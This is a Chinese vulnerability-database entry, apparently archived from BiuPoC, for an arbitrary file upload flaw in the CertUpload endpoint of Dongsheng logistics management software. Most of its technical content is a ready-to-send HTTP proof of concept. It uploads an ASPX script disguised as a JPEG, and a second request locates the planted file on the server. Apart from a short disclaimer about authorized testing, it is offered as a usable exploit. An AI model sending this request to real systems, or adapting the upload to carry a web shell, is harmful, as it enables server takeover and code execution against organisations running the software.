---
title: 东胜物流软件 CertUpload 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 东胜
product: 东胜物流管理软件
published: '2024-11-18'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/fd2d1c52-e3b3-47af-af4a-34b2974358ef
biupoc_url: https://poc.biu.life/ti/pTom9lbNd5t7cFag5_GadvqFF76_C5AZdhhwtttpK4R5Oa_FihB2-_fWhri41CGkpjzP97XllH6ttFWcGddw2XBhil1dKxBSMZHW9XRJGWb9
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6CertUpload%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1858456344556519425
- https://ddpoc.com/DVB-2024-8470.html
- https://blog.csdn.net/qq_41904294/article/details/143897978
- https://www.ihonker.com/thread-33364-1-1.html
- https://github.com/eeeeeeeeee-code/POC
- https://mrxn.net/jswz/dongsheng-SoftMng-FileInputHandler-Upload-RCE.html
- https://cn-sec.com/archives/4930856.html
- https://axsec.blog.csdn.net/article/details/143897978
---

# 东胜物流软件 CertUpload 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pTom9lbNd5t7cFag5_GadvqFF76_C5AZdhhwtttpK4R5Oa_FihB2-_fWhri41CGkpjzP97XllH6ttFWcGddw2XBhil1dKxBSMZHW9XRJGWb9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：东胜物流管理软件
- **收录日期**：2024-11-18
- **PoC 状态**：Public

## 描述

文件上传漏洞发生在应用程序允许用户上传文件的功能中，如果上传功能未能正确地验证和限制上传文件的类型和内容，攻击者可能利用此漏洞上传恶意文件，如包含可执行代码的脚本文件，从而在服务器上执行任意命令，控制或破坏系统。

## PoC

```http
POST /MsWlTruck/CertUpload HTTP/1.1
Host:
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64; rv:52.0) Gecko/20100101 Firefox/52.0
Content-Length: 580
Accept: */*
Accept-Encoding: gzip, deflate, br
Connection: close
Content-Type: multipart/form-data; boundary=--------------------------dewlibperhk4zgad5dyg
 
----------------------------dewlibperhk4zgad5dyg
Content-Disposition: form-data; name="file"; filename="9sxujaitgy.aspx"
Content-Type: image/jpeg
 
<%@Page Language="C#"%>
<%
Response.Write(FormsAuthentication.HashPasswordForStoringInConfigFile("123456", "MD5"));
System.IO.File.Delete(Request.PhysicalPath);
%>
----------------------------dewlibperhk4zgad5dyg
Content-Disposition: form-data; name="TruckNo"
 
1
----------------------------dewlibperhk4zgad5dyg
Content-Disposition: form-data; name="Cert_Type"
 
1
----------------------------dewlibperhk4zgad5dyg--
 
上传定位：
GET /Areas/TruckMng/CertImages/1/9sxujaitgy_20241118131215_9177.aspx HTTP/1.1
Host:
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64; rv:52.0) Gecko/20100101 Firefox/52.0
Accept: */*
Accept-Encoding: gzip, deflate, br
Connection: close
```

独立文件：[`pocs/2024/2024_东胜物流软件-certupload-任意文件上传漏洞.http`](../../pocs/2024/2024_东胜物流软件-certupload-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/fd2d1c52-e3b3-47af-af4a-34b2974358ef
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6CertUpload%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1858456344556519425
- https://ddpoc.com/DVB-2024-8470.html
- https://blog.csdn.net/qq_41904294/article/details/143897978
- https://www.ihonker.com/thread-33364-1-1.html
- https://github.com/eeeeeeeeee-code/POC
- https://mrxn.net/jswz/dongsheng-SoftMng-FileInputHandler-Upload-RCE.html
- https://cn-sec.com/archives/4930856.html
- https://axsec.blog.csdn.net/article/details/143897978
